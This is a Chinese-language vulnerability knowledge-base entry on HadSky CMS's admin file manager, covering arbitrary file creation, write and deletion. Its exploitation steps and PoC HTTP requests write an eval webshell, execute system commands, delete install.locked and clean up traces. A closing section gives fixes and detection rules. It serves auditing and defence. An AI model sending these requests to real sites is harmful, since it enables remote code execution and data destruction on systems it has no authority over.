---
id: web-php-hadsky-filesmanager-arbitrary-file-write-getshell
title: HadSky CMS 后台文件管理器 /app/filesmanager/index.php 任意文件创建/写入/删除：mkfile+save 写 PHP webshell
type: scenario
domain: web
path: web/php
technique: hadsky-filesmanager-arbitrary-file-write
tags:
- php
- hadsky
- cms
- file-manager
- arbitrary-file-write
- arbitrary-file-delete
- webshell
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:35:04+08:00'
  notes: 已对照原文与61张图核对：图59 USER ID!=1 鉴权与 suffixs 含 php、图22/23 realpath+$spath 前缀校验、图25/31 mkfile file_put_contents 空内容、图34/35/36 save 写入 <?php eval($_REQUEST[1]);?> 且响应固定“保存失败”但文件已落地、图37/40 123.php?1=phpinfo(); 执行、图38/39/40 del 删除、图43 绝对路径删 install.locked 成功。产品按图47 HadSkyInstallComplete 与 /puyuetian/ 目录确认；hadsky7.7.6 仅为目录名，原文未声明受影响区间，未设置版本。重装链未打通（图55 报 Can't create database），已由作者跳过。无 CVE、无 sources/source_url；未复跑
url: /docs/web/php/web-php-hadsky-filesmanager-arbitrary-file-write-getshell/
draft: false
kb_aliases:
- HadSky 文件管理 getshell
- puyuetian filesmanager 任意文件写入
- type=mkfile save filecontent
- 保存失败 C:\\phpStudy\\WWW
- HadSky 任意文件删除 install.locked
---

## 一句话结论

HadSky CMS（puyuetian 内核）的后台文件管理器 `/app/filesmanager/index.php`（入口 `index.php?c=app&a=filesmanager:index`）把 `path`、`mkname`、`filecontent` 直接交给 `file_put_contents` / `unlink`：超级管理员（USER ID=1）先用 `type=mkfile` 建空文件、再用 `type=save` 写入 `<?php eval($_REQUEST[1]);?>`，即可在 Web 根下落地 webshell 执行命令；同一接口还能任意删除站内文件（如 `install/install.locked`）。

## 原理

- **鉴权与路径限制**：文件开头 `if ($_G['USER']['ID'] != 1)` 拒绝非创始人；`$path = realpath($_GET['path'])` 后用 `strpos($path, $spath) !== 0` 限制路径必须位于站点根目录下，因此读写删除都被限定在 Web 根内（原文目标 `C:\phpStudy\WWW`）。
- **允许的扩展名**：`$suffixs = "html,htm,hst,php,js,css,txt,log"`，`.php` 在编辑/保存白名单里——文件管理器把 PHP 当作普通可编辑文本，这是关键错误。
- **type=mkfile**：`$mkname = $_GET['mkname']`，只检查 `file_exists($path."/".$mkname)`，随后 `file_put_contents($path . "/{$mkname}", '')` 创建空文件；`mkname` 未过滤扩展名，可直接建 `123.php`。
- **type=save**：取 `$suffix = substr($path, strrpos($path,'.')+1)` 判断在白名单内后，`$r = file_put_contents($path, $_POST['filecontent'])`；写入内容完全可控，且响应固定为 `保存失败: <path>`（第二个参数是数据而非成功信息），实际上文件已写入——原文写入 `123.php` 后访问 `/123.php?1=phpinfo();` 直接执行 phpinfo。
- **type=del**：`$r = unlink($path)` 删除站内任意文件；原文用绝对路径 `C://phpStudy/WWW/install/install.locked` 删除了安装锁文件，使 `/install/` 重新可访问（但其后的重装 getshell 链未打通，见下）。
- **type=edit**：`file_get_contents($path)` 回显文件内容（扩展名白名单同上），可读取站内源码/配置，为后续利用提供信息。
- **type=mkdir**：`mkdir($path."/".$mkname)` 建目录，辅助构造落点。
- **为什么是漏洞**：文件管理功能只把"路径在站点根内"当作安全边界，却没有区分"可编辑文本"和"可执行脚本"——白名单里保留了 `php`，加上创建/写入两个接口可自由组合，等价于站点根内任意文件写入，Web 服务器又会解析 `.php`，于是形成 RCE。
- **测试环境**：原文用 phpStudy + PHP 5.6.27 + nginx 1.11.5，源码目录名 `hadsky7.7.6`（原文未声明受影响版本区间）。

## 触发条件

- 目标为 HadSky CMS（puyuetian 内核），后台文件管理器 `/app/filesmanager/index.php` 可达。
- 攻击者已持有创始人账号（USER ID=1）会话——通过默认/弱口令、后台权限提升或其它漏洞取得；普通用户/非 ID=1 账号会被 `无权操作` 拦截。
- Web 进程对站点根目录可写（CMS 安装要求），且 Web 服务器解析 `.php`。
- `path` 必须在站点根内（`realpath` 后前缀校验），但站点根已足够写 webshell。

## 利用步骤

1. 登录后台（创始人账号），确认文件管理器入口：`/index.php?c=app&a=filesmanager:index`。
2. 创建空 PHP 文件：`GET /index.php?c=app&a=filesmanager:index&type=mkfile&mkname=123.php`，响应 `{"state":"ok"}`。
3. 写入 PHP 代码：`POST /index.php?c=app&a=filesmanager:index&type=save&path=123.php`，body `filecontent=<?php eval($_REQUEST[1]);?>`。响应会显示 `保存失败: C:\...\123.php`，属误导性提示，文件实际已写入。
4. 访问 `http://target/123.php?1=phpinfo();` 验证执行（原文弹出 PHP 5.6.27 信息页）；也可直接 `?1=system('whoami');`。
5. 清理痕迹：`GET /index.php?c=app&a=filesmanager:index&type=del&path=123.php` 删除文件；同理可删除 `install/install.locked` 等站内任意文件。
6. 需要读源码/配置时用 `type=edit&path=<站内文件>`，白名单扩展名内的内容会被 JSON 回显。

## PoC

```http
# 1) 创建空文件（c/a 参数也可用 POST 表单）
GET /index.php?c=app&a=filesmanager:index&type=mkfile&mkname=123.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<创始人会话>

# 2) 写入 webshell
POST /index.php?c=app&a=filesmanager:index&type=save&path=123.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<创始人会话>
Content-Type: application/x-www-form-urlencoded

filecontent=<?php eval($_REQUEST[1]);?>

# 3) 执行
GET /123.php?1=system('whoami'); HTTP/1.1
Host: target

# 4) 任意删除（站内）
GET /index.php?c=app&a=filesmanager:index&type=del&path=install/install.locked HTTP/1.1
Host: target
Cookie: PHPSESSID=<创始人会话>
```

## 变体与关联

- **CSRF 放大**：save/mkfile 请求没有 CSRF token，可在管理员登录态下由第三方页面自动提交完成同样的写入，见 [[web-generic-csrf-hadsky-filesmanager-file-write-webshell]]。
- **删除 + 重装链（未打通）**：原文删除 `install/install.locked` 后重装向导可进入，并尝试在 `mysql_database` 等字段注入 `eval($_REQUEST[123])` 写入 `puyuetian/mysql/config.php`；但建库阶段报 `Can't create database 'eval($_REQUEST[123]);'`，且配置文件首行 `if (!defined('puyuetian')) exit('403');` 使直接访问返回 403，链接未打通，仅记录思路。
- **同模式文件管理器**：taocms 等 CMS 的后台文件管理也有 create+save 组合 getshell，见 [[web-php-taocms-file-manager-arbitrary-read-write-delete]]；审计时重点看后缀白名单是否包含 php、创建与写内容接口是否分离。
- **路径限制**：`realpath`+前缀校验把落点限制在站点根内；若目标站点根之外还需写入（如计划任务、其他站点），需要另找不经该校验的接口。

## 检测与防御

- **修复**：文件管理器的可编辑扩展名白名单移除 `php/php5/phtml/phar` 等可执行脚本，只允许纯文本/静态资源；保存前用 `realpath` 校验并禁止写入可执行目录；创建/写入/删除操作统一做 CSRF token 与二次确认。
- **加固**：`install/` 目录在安装后整目录删除或设为只读，`install.locked` 之外再加服务端安装状态校验；Web 服务器对可写目录禁止 PHP 解析；后台强制强口令与 IP 白名单；限制 USER ID=1 的使用场景。
- **检测**：监控 `type=mkfile`/`type=save`/`type=del` 请求及 `filecontent` 中的 `<?php`、`eval`、`system`；审计 Web 根目录新增 `.php` 文件与文件内容变更；关注 `保存失败` 响应后紧接的可疑 `.php` 访问。
